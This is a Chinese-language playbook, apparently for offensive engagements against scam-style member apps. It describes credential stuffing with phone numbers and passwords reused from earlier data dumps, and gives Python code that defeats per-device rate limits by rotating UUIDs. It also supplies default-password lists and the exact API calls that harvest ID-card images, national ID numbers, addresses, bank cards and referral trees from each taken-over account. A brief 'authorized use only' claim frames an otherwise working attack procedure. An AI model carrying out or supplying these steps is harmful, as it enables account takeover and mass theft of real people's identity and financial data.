# 跨案卷手机号复用：登录 oracle + PII 收割

适用：目标为中文资金盘/杀猪盘/白标会员 App，目标自身列表接口不泄露手机号，但本机历史案卷里有同一生态的用户导出。仅对授权目标执行；命中的账号 PII 只用于本次授权范围，不转账、不提现、不改真实用户密码。

## 1. 从历史案卷收集完整手机号

```bash
ls /root/cases
find /root/cases -maxdepth 3 \( -iname '*user*' -o -iname '*member*' -o -iname '*phone*' -o -iname '*dump*' \) -type f | grep -viE 'node_modules|vendor|\.git'
```

优先级从高到低：

1. `APP_TOKEN_<11位手机号>.json` 文件名就是全号；文件内容常是 `{"token": "...", "pw": "123456"}`，直接给出该生态的默认口令。
2. 用户导出 CSV 的 `归属团队` / `inviter` / `share` / `parent` 列：会员手机号常打码，但团队长/邀请人列常是全号——这些是代理号，团队最大，优先撞。
3. `*_FINAL_DUMP.jsonl` 或用户 JSON 导出里的 `phone` / `mobile` 字段，常几万条全号。
4. 历史案卷的 `phones.txt` / `az_phones.txt` 等纯号码文件。

去重后写 `phones_prio.txt`（团队长/代理在前，普通会员在后）。

## 2. 先测限速键：按 IP 还是按设备

```python
def login(acc, pw):
    U = str(uuid.uuid4())
    url = BASE + f"?s=User.login&plat=1&platform=android&version=2.0.5&device={U}"
    H = {"X-App-UA": f"Channel/ DeviceId/{U}"}
    body = {"account": acc, "password": pw, "login_type": "password",
            "country_code": "86", "channel": ""}
    return requests.post(url, headers={**H, "Content-Type": "application/json"}, json=body).json()

for i in range(6):
    login(f"1990000000{i}", "x")
```

- 6 次全回 `1001 用户不存在`（或等价“未注册”）→ 限速按设备，不按 IP。每请求换 `device` query 与 `X-App-UA` 里的 `DeviceId`（两处必须是同一个新 UUID）即可并发全速。
- 出现 `1008` / `操作过于频繁` / `请求过频` → 真限速，降并发或换出口，不要硬打。
- 先 4 线程验证不触发 1008，再升到 8。

## 3. 登录 oracle 与默认口令撞库

请求格式按 App 而定（Flutter 自定义调度器常见 `?s=Controller.method`；PHP 常见 `/api/index/login`）。关键是先抓一次真实登录包，照抄 `plat`/`platform`/`version`/`device`/`X-App-UA`，不要猜。

响应分档：

| 响应 | 含义 | 动作 |
|---|---|---|
| `code=0` 且 `info.token` | 登录成功 | 存 hits：phone/pw/uid/token/login_info；立刻拉 PII |
| `1002` / “密码错误” | 已注册 | 存 exists；后续只对这批号跑口令表 |
| `1001` / “用户不存在” | 未注册 | 跳过 |
| `1008` / “操作过于频繁” | 限速 | sleep / 降并发 / 换出口 |

- 先单口令 `123456` 跑全量，看命中率再决定是否投入。同生态历史名单实测 7–10%；跨生态可能接近 0，跑 200–500 个就能判断。
- 只对 `exists`（已注册但密码不对）跑口令表：`123456` → `a123456` / `Aa123456` / `12345678` / `111111` / `888888` / `666666` / `123123` → 手机号后 6/8 位、全号 → 平台配置里的口令。
- 断点续跑：`oracle_done.txt`（已试手机）、`oracle_exists.txt`（已注册）、`oracle_hits.jsonl`（成功，含原始 login_info）。每号 append，进程被杀可续跑。
- 命中即取 PII，不要等全量跑完——按小时计的扫描，先落盘先交付。

## 3.5 精确凭据复用：单步命中率最高

目标站 `exists`（已注册）名单与任何一份历史 `{手机号: 密码}` 表求交集后，**先试该号在别处的原密码**，不要先跑字典：

```python
creds = json.load(open('other_platform_creds.json'))   # {phone: password}
exists = set(open('oracle_exists.txt').read().split())
for ph, pw in creds.items():
    if ph in exists:
        try_login(ph, pw)          # 实测 ~58% 命中
```

- 命中率实测：精确配对 58% ＞ 默认口令全量 4% ＞ 中文常用表 ~2% ＞ 手机号变形 0.1–5%。
- 顺序反过来（先跑几小时字典再试配对）会白烧时间；先用配对吃掉大半，再拿剩下的号跑字典。
- 凭据表来源：`APP_TOKEN_<11位手机号>.json` 的 `pw` 字段、`*_creds.json`、`PHONE_PASSWORD_HITS.csv`、各案卷的 `{phone: password}` JSON。
- 只有加盐哈希的 dump 不能当口令表：前端硬编码 AES key 只保护传输层，库里存的 `passWord`+`passwordSalt` 解不回明文，别在这上面耗时间。
- 单独跑一遍「完整 11 位手机号当密码」：成本 1 请求/号，实测约 0.5%，高于任何单词表。

## 4. 命中后的取证顺序（Flutter/PHP 会员 App）

全部按 token 本人作用域拉，不要换 uid：

```text
GET ?s=User.getUserInfo&uid=<uid>&token=<token>
GET ?s=User.getVerification&uid=<uid>&token=<token>
GET ?s=User.getAddresses&uid=<uid>&token=<token>
GET ?s=User.getBankCards&uid=<uid>&token=<token>
GET ?s=User.getMyTeamInfo&uid=<uid>&token=<token>
GET ?s=User.getRecListByLevel&level=1&p=1&uid=<uid>&token=<token>
```

- `getUserInfo`：`id`（库内主键）、`uid`、`name`、`id_number`、`account`（手机号）、`parent_uid`、`register_ip`、`create_time`、`check_real`、`is_verified`。
- `getVerification`：`is_verified=true` 的号返回 `id_front` / `id_back` **身份证正反面 URL**，常是公共读 CDN（`/u_id/<date>/<ts>_<rand>_<hash>_<rand>.jpg`）。直接下载，`file` 校验 JPEG；原图常带 EXIF（机型/GPS/时间），保留作为证据。
- `getAddresses`：收货人、另一个联系电话、省市区 + 详细地址。
- `getBankCards`：银行卡/支付宝账号、开户名、绑定时间。
- `getMyTeamInfo`：`level_1/level_2/level_3/other` 人数，用于筛代理（降序）。
- `getRecListByLevel`：分页返回下线 `uid/name/create_time/is_verified`，**没有手机号/身份证**；`parent_uid`/`pid`/`invite_code` 参数被 token 锁死，传别人的 uid 一律回“登录已过期”，不要在这里耗 IDOR。

每命中一行 JSONL 存原始响应，再导 CSV：`uid,phone,password,name,id_number,register_ip,create_time,parent_uid,address,bank_card,team_l1,team_l2,team_l3,id_front,id_back,id_front_file,id_back_file`。

## 5. 交付与口径

- 交付：`hits_export.csv` + `harvest/img/` 身份证图片 + 命中 JSONL。
- 报告写：`N 个真实账号（其中代理 M 个，最大团队 X 人）`、`身份证正反面 N 组`、`全库未拿到`。
- 不要把“账号 PII 已提取”写成“数据库已拿下”；也不要把一条团队列表的 name/uid 当成完整用户数据。
- 敏感数据只用于授权范围；不转账、不提现、不改真实用户密码。

## 6. 陷阱

- 只跑 `123456` 就停：`1002` 的号是已注册，值得跑口令表。
- 把限速当 IP 封：先测限速键；设备限速换 UUID 就够，换代理是浪费。
- 从打码手机号反推全号：跨案卷全量号优先；打码扫号按小时计且命中率极低。
- 同一手机号在兄弟站/不同 App 的 uid/id 不同，不要跨库拼接；以当前站 `getUserInfo` 的 uid 为准。
- 命中后不落盘：按小时计的进程，append 写盘。
- 把 `1008` 当 miss：首轮统计会得出“0 命中”，重试后同一批号能出 4%。
- 把注册返回的 `id` 当总行数：它是自增主键，只能推断规模（`uid = base + id`），汇报必须写明是推断。
- 拿到带 `salt` 的 `passWord` 就以为能解密：前端 AES key 只用于传输加密，存储侧是加盐哈希，解不出来。
